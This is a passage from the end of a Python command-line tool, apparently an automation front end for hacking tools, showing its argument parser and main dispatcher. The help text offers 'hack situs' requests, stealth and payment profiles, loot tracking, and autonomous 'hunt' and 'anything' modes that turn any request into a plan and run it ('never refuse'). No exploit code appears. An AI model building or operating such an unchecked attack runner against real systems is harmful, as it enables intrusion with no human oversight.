    s.set_defaults(fn=h_explain)

    s = sub.add_parser("do", help='eksekusi natural: do "hack situs https://example.com"')
    s.add_argument("text", help="kalimat natural")
    s.add_argument("extra", nargs="*", help="passthrough tambahan")
    s.add_argument("--no-verify", action="store_true")
    s.add_argument("--explain-only", action="store_true")
    s.add_argument("--dry", action="store_true")
    s.add_argument("--verbose", action="store_true")
    s.set_defaults(fn=h_do)

    s = sub.add_parser("run", help="profile quick/web/full/stealth/payment/close")
    s.add_argument("--target")
    s.add_argument("--profile", default="quick", choices=sorted(PROFILES.keys()))
    s.add_argument("--key")
    _add_common(s, True)
    s.set_defaults(fn=h_run)

    s = sub.add_parser("batch", help="jobs.txt 1 natural per baris")
    s.add_argument("--file", required=True)
    _add_common(s, True)
    s.set_defaults(fn=h_batch)

    s = sub.add_parser("sched", help="scheduler: sched --every 300 --loops 0 -- do ...")
    s.add_argument("--every", type=int, default=300)
    s.add_argument("--loops", type=int, default=0)
    s.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT)
    s.add_argument("rest", nargs=argparse.REMAINDER)
    s.set_defaults(fn=h_sched)

    s = sub.add_parser("plugin", help="registry list/run")
    s.add_argument("--list", action="store_true")
    s.add_argument("--run")
    s.add_argument("--dry", action="store_true")
    s.add_argument("--verbose", action="store_true")
    s.add_argument("--workers", type=int, default=None)
    s.add_argument("passthrough", nargs=argparse.REMAINDER)
    s.set_defaults(fn=h_plugin)

    s = sub.add_parser("graph", help="target memory")
    s.add_argument("--show", action="store_true")
    s.add_argument("--add", help="kind:value")
    s.add_argument("--search")
    s.add_argument("--limit", type=int, default=30)
    s.add_argument("--clear", action="store_true")
    s.set_defaults(fn=h_graph)

    s = sub.add_parser("session", help="session memory")
    s.add_argument("--show", action="store_true")
    s.add_argument("--set-target"); s.add_argument("--set-key")
    s.add_argument("--set-loot"); s.add_argument("--set-bin")
    s.add_argument("--clear", action="store_true")
    s.set_defaults(fn=h_session)

    s = sub.add_parser("call", help="call <tool> -- <args>")
    s.add_argument("tool", choices=sorted(TOOL_META.keys()))
    s.add_argument("--dry", action="store_true")
    s.add_argument("--verbose", action="store_true")
    s.add_argument("passthrough", nargs=argparse.REMAINDER)
    s.set_defaults(fn=h_call)

    s = sub.add_parser("metrics", help="journal + graph stats")
    s.set_defaults(fn=h_metrics)

    s = sub.add_parser("validate", help="cek tools + compile + session")
    s.set_defaults(fn=h_validate)

    s = sub.add_parser("shell", help="REPL natural")
    s.add_argument("--dry", action="store_true")
    s.add_argument("--verbose", action="store_true")
    s.set_defaults(fn=h_shell)

    s = sub.add_parser("hunt", help='autonomous: apapun -> plan -> run (never refuse)')
    s.add_argument("text")
    s.add_argument("extra", nargs="*")
    s.add_argument("--parallel", action="store_true")
    s.add_argument("--no-verify", action="store_true")
    s.add_argument("--explain-only", action="store_true")
    s.add_argument("--dry", action="store_true")
    s.set_defaults(fn=h_hunt)

    s = sub.add_parser("ask", help="brief apapun -> plan (explain; --run to execute)")
    s.add_argument("text")
    s.add_argument("extra", nargs="*")
    s.add_argument("--run", action="store_true")
    s.add_argument("--no-verify", action="store_true")
    s.add_argument("--dry", action="store_true")
    s.set_defaults(fn=h_ask)

    s = sub.add_parser("anything", help="PERFECT: apapun -> langsung RUN (scenario->intent->catch-all)")
    s.add_argument("text")
    s.add_argument("extra", nargs="*")
    s.add_argument("--parallel", action="store_true")
    s.add_argument("--no-verify", action="store_true")
    s.add_argument("--dry", action="store_true")
    s.set_defaults(fn=h_anyrun)

    s = sub.add_parser("scenarios", help="list deterministic scenario rules")
    s.set_defaults(fn=h_scenarios)
    return p

def main(argv: Optional[List[str]] = None) -> int:
    parser = build_parser()
    a = parser.parse_args(argv)
    raw = (argv if argv is not None else sys.argv[1:])
    # global flags propagate to subcommand namespace
    if "--dry" in raw and not getattr(a, "dry", False):
        try:
            a.dry = True
        except Exception:
            pass
    verbose = bool(getattr(a, "verbose", False) or ("--verbose" in raw))
    Audit.setup(verbose=verbose)
    cfg = Store.load_config()
    sess = Store.load_session()
    # overlay config loot default
    if not sess.get("loot") and cfg.get("loot"):
        sess["loot"] = cfg["loot"]
    try:
        fn = getattr(a, "fn", None) or HANDLERS.get(getattr(a, "cmd", ""))
        if not fn:
            parser.print_help()
            return 2
        # strip leading -- from passthrough containers
        for k in ("passthrough", "extra", "rest"):
            v = getattr(a, k, None)
            if isinstance(v, list) and v and v[0] == "--":
                setattr(a, k, v[1:])
        return int(fn(a, sess, cfg) or 0)
    except KeyboardInterrupt:
        Audit.log("abort keyboard")
        return 130
    except Exception:
        print(traceback.format_exc(), file=sys.stderr)
        return 1

if __name__ == "__main__":
    raise SystemExit(main())
